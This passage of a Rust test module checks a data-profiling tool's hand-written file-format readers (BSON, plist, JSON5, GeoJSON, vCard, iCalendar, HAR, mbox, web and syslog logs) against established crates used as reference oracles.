            Err(bson::de::Error::Io(e)) if e.kind() == std::io::ErrorKind::UnexpectedEof => {
                break;
            }
            Err(e) => return Err(anyhow!("{e}")),
        }
    }
    Ok(profiler.finish())
}

/// Cross-verification oracle for the hand-rolled BSON decoder
/// (`bson_support` - see Cargo.toml) against the real `bson` crate
/// (the official MongoDB Rust driver's own crate), kept as a dev-only
/// dependency for exactly this purpose.
#[cfg(feature = "bson")]
#[test]
fn bson_reader_matches_the_bson_crate_output_exactly() {
    for f in [
        "tests/fixtures/sample.bson",
        "tests/fixtures/type_detection.bson",
        "tests/fixtures/edge_bson_rare_types.bson",
    ] {
        let path = Path::new(f);
        let mine = bson_support::columns_from_bson(path, None, 100)
            .unwrap_or_else(|e| panic!("{f}: hand-rolled reader failed: {e:?}"));
        let theirs = columns_from_bson_via_bson_crate(path, 100)
            .unwrap_or_else(|e| panic!("{f}: bson-crate-based oracle failed: {e:?}"));

        assert_eq!(
            mine.iter().map(|c| &c.name).collect::<Vec<_>>(),
            theirs.iter().map(|c| &c.name).collect::<Vec<_>>(),
            "{f}: column names differ"
        );
        for (m, t) in mine.iter().zip(theirs.iter()) {
            assert_eq!(
                m.current_type, t.current_type,
                "{f} col '{}': current_type",
                m.name
            );
            assert_eq!(
                m.ideal_type, t.ideal_type,
                "{f} col '{}': ideal_type",
                m.name
            );
            assert_eq!(
                m.sample_values, t.sample_values,
                "{f} col '{}': sample_values",
                m.name
            );
        }
    }
}

/// Test-only bridge from a real `plist::Value` (the widely-used pure-
/// Rust `plist` crate's own dynamic value type) to this project's
/// `JsonValue`. `binary_style_dates` selects which of this project's
/// own two, deliberately different, date renderings to match - the
/// XML reader keeps the literal `<date>` text (a `Z`-suffixed ISO
/// 8601 string), while the binary reader converts Apple's own
/// reference-date `f64` offset through this project's `EpochDateTime`
/// machinery (no `Z` suffix, matching Avro/Parquet's own timestamp
/// convention) - see `plist_support`'s own `xp_read_value`/`Bplist::
/// read_object` for the two real call sites this mirrors.
#[cfg(all(test, feature = "plist"))]
fn plist_value_to_json(v: &plist::Value, binary_style_dates: bool) -> JsonValue {
    match v {
        plist::Value::Array(items) => JsonValue::Array(
            items
                .iter()
                .map(|v| plist_value_to_json(v, binary_style_dates))
                .collect(),
        ),
        plist::Value::Dictionary(dict) => JsonValue::Object(
            dict.iter()
                .map(|(k, v)| (k.clone(), plist_value_to_json(v, binary_style_dates)))
                .collect(),
        ),
        plist::Value::Boolean(b) => JsonValue::from(*b),
        plist::Value::Data(bytes) => {
            JsonValue::from(bytes.iter().map(|b| format!("{b:02x}")).collect::<String>())
        }
        plist::Value::Date(d) => {
            if binary_style_dates {
                let dur = std::time::SystemTime::from(*d)
                    .duration_since(std::time::UNIX_EPOCH)
                    .unwrap_or_default();
                EpochDateTime::from_unix_seconds(dur.as_secs() as i64, dur.subsec_nanos())
                    .map_or(JsonValue::Null, |dt| JsonValue::from(dt.format_t_frac(3)))
            } else {
                JsonValue::from(d.to_xml_format())
            }
        }
        plist::Value::Real(f) => {
            json_support::Number::from_f64(*f).map_or(JsonValue::Null, JsonValue::Number)
        }
        plist::Value::Integer(i) => i
            .as_signed()
            .map(JsonValue::from)
            .or_else(|| i.as_unsigned().map(JsonValue::from))
            .unwrap_or(JsonValue::Null),
        plist::Value::String(s) => JsonValue::from(s.clone()),
        plist::Value::Uid(_) => JsonValue::from("(uid)"),
        _ => JsonValue::Null,
    }
}

/// Test-only: producing the "expected" side of `plist_reader_matches_
/// the_plist_crate_output_exactly` - reads via the real `plist` crate
/// (kept as a dev-only cross-verification oracle, see Cargo.toml)
/// rather than this project's own hand-rolled `plist_support`, then
/// applies the identical dual-mode (dict -> one record, array ->
/// array-of-records) record-shape choice `plist_support::profile_
/// root_value` makes.
#[cfg(all(test, feature = "plist"))]
fn columns_from_plist_via_plist_crate(
    path: &Path,
    n_samples: usize,
    binary_style_dates: bool,
) -> Result<Vec<ColumnProfile>> {
    let value = plist::Value::from_file(path)?;
    let json = plist_value_to_json(&value, binary_style_dates);
    match json {
        JsonValue::Array(items) if items.iter().all(JsonValue::is_object) => {
            let records: Vec<json_support::Map> = items
                .into_iter()
                .map(|v| match v {
                    JsonValue::Object(m) => m,
                    _ => unreachable!(),
                })
                .collect();
            Ok(profile_json_records(&records, n_samples))
        }
        JsonValue::Object(m) => Ok(profile_json_records(&[m], n_samples)),
        other => {
            let total = if let JsonValue::Array(items) = &other {
                items.len()
            } else {
                1
            };
            let items = match other {
                JsonValue::Array(items) => items,
                single => vec![single],
            };
            let refs: Vec<&JsonValue> = items.iter().filter(|v| !v.is_null()).collect();
            Ok(profile_json_path(
                "value".to_string(),
                total,
                refs,
                n_samples,
            ))
        }
    }
}

/// Cross-verification oracle for the hand-rolled plist reader
/// (`plist_support` - both the XML and binary `bplist00` variants)
/// against the real `plist` crate, kept as a dev-only dependency for
/// exactly this purpose.
#[cfg(feature = "plist")]
#[test]
fn plist_reader_matches_the_plist_crate_output_exactly() {
    for (f, binary_style_dates) in [
        ("tests/fixtures/sample.plist", false),
        ("tests/fixtures/type_detection.plist", false),
        (
            "tests/fixtures/edge_plist_binary_type_detection.plist",
            true,
        ),
        (
            "tests/fixtures/edge_plist_array_spans_multiple_window_refills.plist",
            false,
        ),
    ] {
        let path = Path::new(f);
        let mine = plist_support::columns_from_plist(path, None, 100)
            .unwrap_or_else(|e| panic!("{f}: hand-rolled reader failed: {e:?}"));
        let theirs = columns_from_plist_via_plist_crate(path, 100, binary_style_dates)
            .unwrap_or_else(|e| panic!("{f}: plist-crate-based oracle failed: {e:?}"));

        assert_eq!(
            mine.iter().map(|c| &c.name).collect::<Vec<_>>(),
            theirs.iter().map(|c| &c.name).collect::<Vec<_>>(),
            "{f}: column names differ"
        );
        for (m, t) in mine.iter().zip(theirs.iter()) {
            assert_eq!(
                m.current_type, t.current_type,
                "{f} col '{}': current_type",
                m.name
            );
            assert_eq!(
                m.ideal_type, t.ideal_type,
                "{f} col '{}': ideal_type",
                m.name
            );
            assert_eq!(
                m.sample_values, t.sample_values,
                "{f} col '{}': sample_values",
                m.name
            );
        }
    }
}

/// Test-only bridge from a real `serde_json::Value` (what the real
/// `json5` crate deserializes into directly - it works with any
/// `serde::Deserialize` target, `serde_json::Value` included - and
/// what the real `geojson` crate's own `properties`/`id` fields are
/// typed as too) to this project's own `JsonValue`. Trivial, since
/// both types share the identical six-variant shape by design (see
/// `json_support::Value`'s own doc comment).
#[cfg(all(test, any(feature = "json5", feature = "geojson")))]
fn serde_json_value_to_json(v: &serde_json::Value) -> JsonValue {
    match v {
        serde_json::Value::Null => JsonValue::Null,
        serde_json::Value::Bool(b) => JsonValue::from(*b),
        serde_json::Value::Number(n) => n
            .as_i64()
            .map(JsonValue::from)
            .or_else(|| n.as_u64().map(JsonValue::from))
            .or_else(|| n.as_f64().map(JsonValue::from))
            .unwrap_or(JsonValue::Null),
        serde_json::Value::String(s) => JsonValue::from(s.clone()),
        serde_json::Value::Array(items) => {
            JsonValue::Array(items.iter().map(serde_json_value_to_json).collect())
        }
        serde_json::Value::Object(m) => JsonValue::Object(
            m.iter()
                .map(|(k, v)| (k.clone(), serde_json_value_to_json(v)))
                .collect(),
        ),
    }
}

/// Test-only: producing the "expected" side of `json5_reader_matches_
/// the_json5_crate_output_exactly` - parses via the real `json5`
/// crate (kept as a dev-only cross-verification oracle, see
/// Cargo.toml) rather than this project's own hand-rolled `json5_
/// support`, then applies the identical dual-mode ending every other
/// JSON-shaped reader in this project already uses.
#[cfg(all(test, feature = "json5"))]
fn columns_from_json5_via_json5_crate(path: &Path, n_samples: usize) -> Result<Vec<ColumnProfile>> {
    let text = fs::read_to_string(path)?;
    let value: serde_json::Value = json5::from_str(&text).map_err(|e| anyhow!("{e}"))?;
    let value = serde_json_value_to_json(&value);
    match value {
        JsonValue::Array(items) if items.iter().all(JsonValue::is_object) => {
            let records: Vec<json_support::Map> = items
                .into_iter()
                .map(|v| match v {
                    JsonValue::Object(m) => m,
                    _ => unreachable!(),
                })
                .collect();
            Ok(profile_json_records(&records, n_samples))
        }
        JsonValue::Object(m) => Ok(profile_json_records(&[m], n_samples)),
        other => {
            let total = if let JsonValue::Array(items) = &other {
                items.len()
            } else {
                1
            };
            let items = match other {
                JsonValue::Array(items) => items,
                single => vec![single],
            };
            let refs: Vec<&JsonValue> = items.iter().filter(|v| !v.is_null()).collect();
            Ok(profile_json_path(
                "value".to_string(),
                total,
                refs,
                n_samples,
            ))
        }
    }
}

/// Cross-verification oracle for the hand-rolled JSON5/JSONC parser
/// (`json5_support` - see Cargo.toml) against the real `json5`
/// crate, kept as a dev-only dependency for exactly this purpose.
#[cfg(feature = "json5")]
#[test]
fn json5_reader_matches_the_json5_crate_output_exactly() {
    for f in [
        "tests/fixtures/sample.json5",
        "tests/fixtures/type_detection.json5",
        "tests/fixtures/sample.jsonc",
        "tests/fixtures/edge_json5_full_grammar.json5",
    ] {
        let path = Path::new(f);
        let mine = json5_support::columns_from_json5(path, None, 100)
            .unwrap_or_else(|e| panic!("{f}: hand-rolled reader failed: {e:?}"));
        let theirs = columns_from_json5_via_json5_crate(path, 100)
            .unwrap_or_else(|e| panic!("{f}: json5-crate-based oracle failed: {e:?}"));

        assert_eq!(
            mine.iter().map(|c| &c.name).collect::<Vec<_>>(),
            theirs.iter().map(|c| &c.name).collect::<Vec<_>>(),
            "{f}: column names differ"
        );
        for (m, t) in mine.iter().zip(theirs.iter()) {
            assert_eq!(
                m.current_type, t.current_type,
                "{f} col '{}': current_type",
                m.name
            );
            assert_eq!(
                m.ideal_type, t.ideal_type,
                "{f} col '{}': ideal_type",
                m.name
            );
            assert_eq!(
                m.sample_values, t.sample_values,
                "{f} col '{}': sample_values",
                m.name
            );
        }
    }
}

/// Direct coverage of every relaxation `json5_support` adds beyond
/// standard JSON - comments (both `//` and `/* */`), a trailing
/// comma in both objects and arrays, an unquoted object key, and a
/// single-quoted string - in one small, hand-verified literal rather
/// than only through the fixture-based oracle test above, so a
/// regression in any one relaxation fails with a precise, minimal
/// reproduction.
#[cfg(feature = "json5")]
#[test]
fn json5_reader_handles_every_relaxation_in_one_document() {
    let src = r#"
            {
                // a line comment
                a: 1, /* a block
                         comment */
                'b': 'two',
                "c": [1, 2, 3,],
            }
        "#;
    let value = json5_support::parse(src).expect("valid JSON5");
    let JsonValue::Object(m) = value else {
        panic!("expected an object");
    };
    assert_eq!(m.get("a").and_then(JsonValue::as_i64), Some(1));
    assert_eq!(m.get("b").and_then(JsonValue::as_str), Some("two"));
    assert_eq!(
        m.get("c").and_then(JsonValue::as_array).map(Vec::len),
        Some(3)
    );
}

/// Direct coverage of `har_support::columns_from_har`'s own
/// plumbing - no independent oracle crate needed (HAR is standard
/// JSON with a fixed shape, already exhaustively cross-verified via
/// `json_reader_matches_the_serde_json_crate_output_exactly`), so
/// this asserts directly on the real fixture: `log.entries` becomes
/// the record list, and its own nested `request`/`response`/
/// `timings` objects flatten exactly like any other nested JSON
/// object would.
#[cfg(feature = "har")]
#[test]
fn har_extracts_log_entries_as_the_record_list() {
    let cols = har_support::columns_from_har(Path::new("tests/fixtures/sample.har"), None, 100)
        .expect("sample.har should read cleanly");
    let started = cols
        .iter()
        .find(|c| c.name == "startedDateTime")
        .expect("startedDateTime column");
    assert_eq!(started.ideal_type, "NaiveDate / DateTime");
    assert_eq!(started.row_count, 2);

    let url = cols
        .iter()
        .find(|c| c.name == "request.url")
        .expect("request.url column - nested flattening");
    assert_eq!(url.ideal_type, "URL");

    let ip = cols
        .iter()
        .find(|c| c.name == "serverIPAddress")
        .expect("serverIPAddress column");
    assert_eq!(ip.ideal_type, "IPv4");
}

/// A well-formed JSON document that just isn't a HAR file (no
/// `log.entries` array) is a clear, disclosed error naming exactly
/// what's missing - not a guess, and not confused with a genuine
/// JSON syntax error.
#[cfg(feature = "har")]
#[test]
fn har_without_log_entries_is_a_clear_disclosed_error() {
    let result = har_support::columns_from_har(
        Path::new("tests/fixtures/edge_har_missing_entries.har"),
        None,
        100,
    );
    let err = match result {
        Ok(_) => panic!("expected an error for a file with no log.entries array"),
        Err(e) => e,
    };
    assert!(
        format!("{err:?}").contains("log.entries"),
        "expected an error naming the missing log.entries array, got: {err:?}"
    );
}

/// Test-only: renders a `geojson` crate `GeometryValue` as WKT text,
/// mirroring `geojson_support::geometry_to_wkt`'s own algorithm but
/// built off the real crate's own typed geometry tree instead of raw
/// JSON - a genuinely independent second implementation, not just a
/// second call into the same code, so agreement between the two is
/// real evidence rather than a tautology.
#[cfg(all(test, feature = "geojson"))]
fn geojson_geometry_value_to_wkt(v: &geojson::GeometryValue) -> String {
    fn fmt_coord(c: f64) -> String {
        if c.fract() == 0.0 && c.abs() < 1e15 {
            format!("{c:.0}")
        } else {
            c.to_string()
        }
    }
    fn fmt_pos(p: &geojson::Position) -> String {
        p.as_slice()
            .iter()
            .map(|c| fmt_coord(*c))
            .collect::<Vec<_>>()
            .join(" ")
    }
    fn fmt_positions(ps: &[geojson::Position]) -> String {
        ps.iter().map(fmt_pos).collect::<Vec<_>>().join(", ")
    }
    fn fmt_rings(rings: &[Vec<geojson::Position>]) -> String {
        rings
            .iter()
            .map(|r| format!("({})", fmt_positions(r)))
            .collect::<Vec<_>>()
            .join(", ")
    }
    use geojson::GeometryValue as GV;
    match v {
        GV::Point { coordinates } => format!("POINT({})", fmt_pos(coordinates)),
        GV::MultiPoint { coordinates } => format!("MULTIPOINT({})", fmt_positions(coordinates)),
        GV::LineString { coordinates } => format!("LINESTRING({})", fmt_positions(coordinates)),
        GV::MultiLineString { coordinates } => {
            let parts: Vec<String> = coordinates
                .iter()
                .map(|l| format!("({})", fmt_positions(l)))
                .collect();
            format!("MULTILINESTRING({})", parts.join(", "))
        }
        GV::Polygon { coordinates } => format!("POLYGON({})", fmt_rings(coordinates)),
        GV::MultiPolygon { coordinates } => {
            let parts: Vec<String> = coordinates
                .iter()
                .map(|p| format!("({})", fmt_rings(p)))
                .collect();
            format!("MULTIPOLYGON({})", parts.join(", "))
        }
        GV::GeometryCollection { geometries } => {
            let parts: Vec<String> = geometries
                .iter()
                .map(|g| geojson_geometry_value_to_wkt(&g.value))
                .collect();
            format!("GEOMETRYCOLLECTION({})", parts.join(", "))
        }
    }
}

/// Test-only: producing the "expected" side of `geojson_reader_
/// matches_the_geojson_crate_output_exactly` - parses via the real
/// `geojson` crate (kept as a dev-only cross-verification oracle,
/// see Cargo.toml) rather than this project's own hand-rolled
/// `geojson_support`.
#[cfg(all(test, feature = "geojson"))]
fn columns_from_geojson_via_geojson_crate(
    path: &Path,
    n_samples: usize,
) -> Result<Vec<ColumnProfile>> {
    let text = fs::read_to_string(path)?;
    let doc: geojson::GeoJson = text.parse().map_err(|e| anyhow!("{e}"))?;
    let feature_to_map = |f: &geojson::Feature| -> json_support::Map {
        let mut map = json_support::Map::new();
        if let Some(props) = &f.properties {
            for (k, v) in props {
                map.insert(k.clone(), serde_json_value_to_json(v));
            }
        }
        if let Some(geom) = &f.geometry {
            map.insert(
                "geometry".to_string(),
                JsonValue::from(geojson_geometry_value_to_wkt(&geom.value)),
            );
        }
        if let Some(id) = &f.id {
            let idv = match id {
                geojson::feature::Id::String(s) => JsonValue::from(s.clone()),
                geojson::feature::Id::Number(n) => {
                    serde_json_value_to_json(&serde_json::Value::Number(n.clone()))
                }
            };
            map.insert("id".to_string(), idv);
        }
        map
    };
    match doc {
        geojson::GeoJson::FeatureCollection(fc) => {
            let records: Vec<json_support::Map> = fc.features.iter().map(feature_to_map).collect();
            Ok(profile_json_records(&records, n_samples))
        }
        geojson::GeoJson::Feature(f) => Ok(profile_json_records(&[feature_to_map(&f)], n_samples)),
        geojson::GeoJson::Geometry(g) => {
            let wkt = geojson_geometry_value_to_wkt(&g.value);
            let value = JsonValue::from(wkt);
            Ok(profile_json_path(
                "geometry".to_string(),
                1,
                vec![&value],
                n_samples,
            ))
        }
    }
}

/// Cross-verification oracle for the hand-rolled GeoJSON reader
/// (`geojson_support` - see Cargo.toml) against the real `geojson`
/// crate, kept as a dev-only dependency for exactly this purpose.
#[cfg(feature = "geojson")]
#[test]
fn geojson_reader_matches_the_geojson_crate_output_exactly() {
    for f in [
        "tests/fixtures/sample.geojson",
        "tests/fixtures/type_detection.geojson",
        "tests/fixtures/edge_geojson_bare_geometry.geojson",
        "tests/fixtures/edge_geojson_geometry_types.geojson",
        "tests/fixtures/edge_geojson_bare_feature.geojson",
    ] {
        let path = Path::new(f);
        let mine = geojson_support::columns_from_geojson(path, None, 100)
            .unwrap_or_else(|e| panic!("{f}: hand-rolled reader failed: {e:?}"));
        let theirs = columns_from_geojson_via_geojson_crate(path, 100)
            .unwrap_or_else(|e| panic!("{f}: geojson-crate-based oracle failed: {e:?}"));

        assert_eq!(
            mine.iter().map(|c| &c.name).collect::<Vec<_>>(),
            theirs.iter().map(|c| &c.name).collect::<Vec<_>>(),
            "{f}: column names differ"
        );
        for (m, t) in mine.iter().zip(theirs.iter()) {
            assert_eq!(
                m.current_type, t.current_type,
                "{f} col '{}': current_type",
                m.name
            );
            assert_eq!(
                m.ideal_type, t.ideal_type,
                "{f} col '{}': ideal_type",
                m.name
            );
            assert_eq!(
                m.sample_values, t.sample_values,
                "{f} col '{}': sample_values",
                m.name
            );
        }
    }
}

/// Test-only: producing the "expected" side of the vCard/iCalendar
/// oracle tests - reads via the real `ical` crate (kept as a
/// dev-only cross-verification oracle for both formats' shared
/// content-line grammar, see Cargo.toml) rather than this project's
/// own hand-rolled `vobject_support`/`vcard_support`/`ical_support`.
/// `ical::property::Property` already upper-cases the name and
/// leaves the value's own escaping untouched (confirmed directly
/// against its own source), so only the escape-unquoting and
/// repeated-property pooling this project's own reader does are
/// reproduced here.
#[cfg(all(test, feature = "vcard"))]
fn columns_from_vcard_via_ical_crate(path: &Path, n_samples: usize) -> Result<Vec<ColumnProfile>> {
    let file = fs::File::open(path)?;
    let reader = ical::VcardParser::new(std::io::BufReader::new(file));
    let mut records: Vec<json_support::Map> = Vec::new();
    for contact in reader {
        let contact = contact.map_err(|e| anyhow!("{e}"))?;
        let mut map = json_support::Map::new();
        for prop in contact.properties {
            if prop.name == "VERSION" {
                continue;
            }
            let value = prop.value.unwrap_or_default();
            let value = JsonValue::from(vobject_support::unescape_value(&value));
            vobject_support::insert_pooling(&mut map, prop.name, value);
        }
        records.push(map);
    }
    Ok(profile_json_records(&records, n_samples))
}

/// Cross-verification oracle for the hand-rolled vCard reader
/// (`vcard_support`) against the real `ical` crate, kept as a
/// dev-only dependency for exactly this purpose.
#[cfg(feature = "vcard")]
#[test]
fn vcard_reader_matches_the_ical_crate_output_exactly() {
    for f in [
        "tests/fixtures/sample.vcf",
        "tests/fixtures/type_detection.vcf",
        "tests/fixtures/edge_vcard_folding_and_escapes.vcf",
    ] {
        let path = Path::new(f);
        let mine = vcard_support::columns_from_vcard(path, None, 100)
            .unwrap_or_else(|e| panic!("{f}: hand-rolled reader failed: {e:?}"));
        let theirs = columns_from_vcard_via_ical_crate(path, 100)
            .unwrap_or_else(|e| panic!("{f}: ical-crate-based oracle failed: {e:?}"));

        assert_eq!(
            mine.iter().map(|c| &c.name).collect::<Vec<_>>(),
            theirs.iter().map(|c| &c.name).collect::<Vec<_>>(),
            "{f}: column names differ"
        );
        for (m, t) in mine.iter().zip(theirs.iter()) {
            assert_eq!(
                m.sample_values, t.sample_values,
                "{f} col '{}': sample_values",
                m.name
            );
        }
    }
}

/// Test-only: producing the "expected" side of the iCalendar oracle
/// test - reads via the real `ical` crate's own `IcalParser`, which
/// already does the real BEGIN/END component-nesting work
/// (`IcalCalendar.events`/`.todos`, with `VALARM`/other nested
/// components kept structurally separate rather than flattened in),
/// so this only needs to walk its two record-producing component
/// lists the same way `ical_support` does.
#[cfg(all(test, feature = "icalendar"))]
fn columns_from_ical_via_ical_crate(path: &Path, n_samples: usize) -> Result<Vec<ColumnProfile>> {
    let file = fs::File::open(path)?;
    let reader = ical::IcalParser::new(std::io::BufReader::new(file));
    let props_to_map = |props: Vec<ical::property::Property>| -> json_support::Map {
        let mut map = json_support::Map::new();
        for prop in props {
            let value = prop.value.unwrap_or_default();
            let value = JsonValue::from(vobject_support::unescape_value(&value));
            vobject_support::insert_pooling(&mut map, prop.name, value);
        }
        map
    };
    let mut records: Vec<json_support::Map> = Vec::new();
    for calendar in reader {
        let calendar = calendar.map_err(|e| anyhow!("{e}"))?;
        for event in calendar.events {
            records.push(props_to_map(event.properties));
        }
        for todo in calendar.todos {
            records.push(props_to_map(todo.properties));
        }
    }
    Ok(profile_json_records(&records, n_samples))
}

/// Cross-verification oracle for the hand-rolled iCalendar reader
/// (`ical_support`) against the real `ical` crate, kept as a
/// dev-only dependency for exactly this purpose.
#[cfg(feature = "icalendar")]
#[test]
fn ical_reader_matches_the_ical_crate_output_exactly() {
    for f in [
        "tests/fixtures/sample.ics",
        "tests/fixtures/type_detection.ics",
        "tests/fixtures/edge_icalendar_vtodo_and_folding.ics",
    ] {
        let path = Path::new(f);
        let mine = ical_support::columns_from_ical(path, None, 100)
            .unwrap_or_else(|e| panic!("{f}: hand-rolled reader failed: {e:?}"));
        let theirs = columns_from_ical_via_ical_crate(path, 100)
            .unwrap_or_else(|e| panic!("{f}: ical-crate-based oracle failed: {e:?}"));

        assert_eq!(
            mine.iter().map(|c| &c.name).collect::<Vec<_>>(),
            theirs.iter().map(|c| &c.name).collect::<Vec<_>>(),
            "{f}: column names differ"
        );
        for (m, t) in mine.iter().zip(theirs.iter()) {
            assert_eq!(
                m.sample_values, t.sample_values,
                "{f} col '{}': sample_values",
                m.name
            );
        }
    }
}

/// Direct coverage of `mbox_support`'s own plumbing. No independent
/// Rust oracle crate is trusted here for the full comparison: the
/// only real candidate on crates.io, `mbox-reader 0.2.0`, was
/// checked directly (not assumed reliable) and found to have two
/// real bugs of its own - it silently drops the very last message in
/// a file (its own boundary-scanning loop never flushes the final
/// pending entry once the scan reaches EOF) and it mis-trims a
/// plain LF-terminated envelope line by one byte (`&bytes[..pos -
/// 1]` assumes a CRLF terminator unconditionally, chopping the real
/// last character off an LF-only file's own envelope date) - both
/// confirmed by feeding it this project's own real 3-message
/// `sample.mbox` fixture and observing only 2 messages come back,
/// with the second one's own date string missing its final digit.
/// Trusting it as a full oracle would silently teach this project's
/// own (correct) reader to reproduce those same two bugs. Verified
/// directly against real fixture content instead - including,
/// specifically, that the reader captures every message (matching
/// this project's own "verify against real behavior, not a
/// convenient but unverified dependency" discipline throughout).
#[cfg(feature = "mbox")]
#[test]
fn mbox_reader_captures_every_message_including_the_last() {
    let cols = mbox_support::columns_from_mbox(Path::new("tests/fixtures/sample.mbox"), None, 100)
        .expect("sample.mbox should read cleanly");
    let sender = cols
        .iter()
        .find(|c| c.name == "envelope_sender")
        .expect("envelope_sender column");
    assert_eq!(sender.ideal_type, "Email");
    assert_eq!(
        sender.row_count, 3,
        "all three messages, including the last, must be captured"
    );
    assert_eq!(
        sender.sample_values,
        vec!["alice@example.com", "bob@example.com", "carol@example.com"]
    );

    let subject = cols
        .iter()
        .find(|c| c.name == "Subject")
        .expect("Subject column");
    assert_eq!(
        subject.sample_values,
        vec!["Hello", "Re: Hello", "Third message"]
    );

    let date = cols.iter().find(|c| c.name == "Date").expect("Date column");
    assert_eq!(date.ideal_type, "NaiveDate / DateTime");
}

/// Test-only: `regex` is a dev-dependency now (see Cargo.toml and
/// docs/history's Dependency footprint section) - `weblog_support`'s own
/// hand-rolled parser replaced it at runtime, so this function's only
/// remaining job is producing the "expected" side of
/// `weblog_reader_matches_the_regex_crate_output_exactly`. A near-
/// verbatim copy of what `columns_from_weblog` used to be before that
/// module replaced it.
#[cfg(all(test, feature = "weblog"))]
fn columns_from_weblog_via_regex(
    path: &Path,
    combined: bool,
) -> Result<Vec<(String, String, Vec<String>)>> {
    let pattern = if combined {
        r#"^(\S+) (\S+) (\S+) \[([^\]]+)\] "([^"]*)" (\d{3}|-) (\d+|-) "([^"]*)" "([^"]*)"$"#
    } else {
        r#"^(\S+) (\S+) (\S+) \[([^\]]+)\] "([^"]*)" (\d{3}|-) (\d+|-)$"#
    };
    let re = regex::Regex::new(pattern)?;
    let request_re = regex::Regex::new(r"^(\S+) (\S+) (\S+)$")?;
    let dash_to_none =
        |s: &str| -> Option<String> { if s == "-" { None } else { Some(s.to_string()) } };

    let mut names: Vec<&str> = vec![
        "host",
        "ident",
        "authuser",
        "timestamp",
        "method",
        "path",
        "protocol",
        "status",
        "bytes",
    ];
    if combined {
        names.extend(["referer", "user_agent"]);
    }

    let content = fs::read_to_string(path)?;
    let mut raw: Vec<Vec<Option<String>>> = vec![Vec::new(); names.len()];
    for line in content.lines() {
        if line.trim().is_empty() {
            continue;
        }
        let caps = re
            .captures(line)
            .ok_or_else(|| anyhow!("line doesn't match: {line:?}"))?;
        let (method, req_path, protocol) = match request_re.captures(&caps[5]) {
            Some(c) => (
                Some(c[1].to_string()),
                Some(c[2].to_string()),
                Some(c[3].to_string()),
            ),
            None => (None, None, None),
        };
        let mut values = vec![
            dash_to_none(&caps[1]),
            dash_to_none(&caps[2]),
            dash_to_none(&caps[3]),
            Some(caps[4].to_string()),
            method,
            req_path,
            protocol,
            dash_to_none(&caps[6]),
            dash_to_none(&caps[7]),
        ];
        if combined {
            values.push(dash_to_none(&caps[8]));
            values.push(dash_to_none(&caps[9]));
        }
        for (col_idx, value) in values.into_iter().enumerate() {
            raw[col_idx].push(value);
        }
    }

    Ok(names
        .into_iter()
        .enumerate()
        .map(|(col_idx, name)| {
            let non_null: Vec<String> = raw[col_idx].iter().filter_map(|v| v.clone()).collect();
            let current_type = if non_null.is_empty() {
                "String".to_string()
            } else {
                let refs: Vec<&str> = non_null.iter().map(|s| s.as_str()).collect();
                naive_current_type(&refs).to_string()
            };
            (name.to_string(), current_type, non_null)
        })
        .collect())
}

/// Cross-verification oracle for the hand-rolled Common/Combined Log
/// Format parser (`weblog_support` - see Cargo.toml) against the real
/// `regex` crate, kept as a dev-only dependency for exactly this
/// purpose. Compares column names, `current_type` (run through the
/// same `naive_current_type` both sides use), and every raw value -
/// `ColumnProfile`'s own `ideal_type` isn't compared here since that
/// would just be re-testing `suggest_ideal_type` itself, already
/// covered exhaustively elsewhere; what this test actually needs to
/// prove is that the two *parsers* extract identical field values.
#[cfg(feature = "weblog")]
#[test]
fn weblog_reader_matches_the_regex_crate_output_exactly() {
    for (f, combined) in [
        ("tests/fixtures/sample_common.log", false),
        ("tests/fixtures/sample_combined.log", true),
    ] {
        let path = Path::new(f);
        let mine = weblog_support::columns_from_weblog(path, None, combined)
            .unwrap_or_else(|e| panic!("{f}: hand-rolled reader failed: {e:?}"));
        let theirs = columns_from_weblog_via_regex(path, combined)
            .unwrap_or_else(|e| panic!("{f}: regex-based oracle failed: {e:?}"));

        assert_eq!(
            mine.iter().map(|c| c.name.clone()).collect::<Vec<_>>(),
            theirs.iter().map(|c| c.0.clone()).collect::<Vec<_>>(),
            "{f}: column names differ"
        );
        for (m, (name, current_type, values)) in mine.iter().zip(theirs.iter()) {
            assert_eq!(
                &m.current_type, current_type,
                "{f} col '{name}': current_type"
            );
            assert_eq!(&m.raw_values, values, "{f} col '{name}': raw values");
        }
    }
}

/// Test-only: near-verbatim copy of what `columns_from_syslog` used to
/// be before `syslog_support` replaced it - see the weblog oracle's
/// own doc comment above for why this exists.
#[cfg(all(test, feature = "syslog"))]
fn columns_from_syslog_via_regex(
    path: &Path,
    rfc5424: bool,
) -> Result<Vec<(String, String, Vec<String>)>> {
    let pattern = if rfc5424 {
        r#"^<(\d{1,3})>(\d+) (\S+) (\S+) (\S+) (\S+) (\S+) (-|\[[^\]]*\]) ?(.*)$"#
    } else {
        r"^(?:<(\d{1,3})>)?([A-Za-z]{3}\s+\d{1,2}\s\d{2}:\d{2}:\d{2}) (\S+) ([^:\[]+?)(?:\[(\d+)\])?: ?(.*)$"
    };
    let re = regex::Regex::new(pattern)?;
    let dash_to_none =
        |s: &str| -> Option<String> { if s == "-" { None } else { Some(s.to_string()) } };

    let names: Vec<&str> = if rfc5424 {
        vec![
            "facility",
            "severity",
            "version",
            "timestamp",
            "hostname",
            "app_name",
            "procid",
            "msgid",
            "structured_data",
            "message",
        ]
    } else {
        vec![
            "facility",
            "severity",
            "timestamp",
            "hostname",
            "tag",
            "pid",
            "message",
        ]
    };

    let content = fs::read_to_string(path)?;
    let mut raw: Vec<Vec<Option<String>>> = vec![Vec::new(); names.len()];
    for line in content.lines() {
        if line.trim().is_empty() {
            continue;
        }
        let caps = re
            .captures(line)
            .ok_or_else(|| anyhow!("line doesn't match: {line:?}"))?;
        let pri: Option<u32> = caps.get(1).map(|m| m.as_str().parse::<u32>()).transpose()?;
        let values: Vec<Option<String>> = if rfc5424 {
            let pri = pri.expect("RFC 5424's regex always captures PRI");
            vec![
                Some(syslog_facility_name(pri)),
                Some(syslog_severity_name(pri)),
                Some(caps[2].to_string()),
                Some(caps[3].to_string()),
                dash_to_none(&caps[4]),
                dash_to_none(&caps[5]),
                dash_to_none(&caps[6]),
                dash_to_none(&caps[7]),
                dash_to_none(&caps[8]),
                Some(caps[9].to_string()),
            ]
        } else {
            vec![
                pri.map(syslog_facility_name),
                pri.map(syslog_severity_name),
                Some(caps[2].to_string()),
                Some(caps[3].to_string()),
                Some(caps[4].to_string()),
                caps.get(5).map(|m| m.as_str().to_string()),
                Some(caps[6].to_string()),
            ]
        };
        for (col_idx, value) in values.into_iter().enumerate() {
            raw[col_idx].push(value);
        }
    }

    Ok(names
        .into_iter()
        .enumerate()
        .map(|(col_idx, name)| {
            let non_null: Vec<String> = raw[col_idx].iter().filter_map(|v| v.clone()).collect();
            let current_type = if non_null.is_empty() {
                "String".to_string()
            } else {
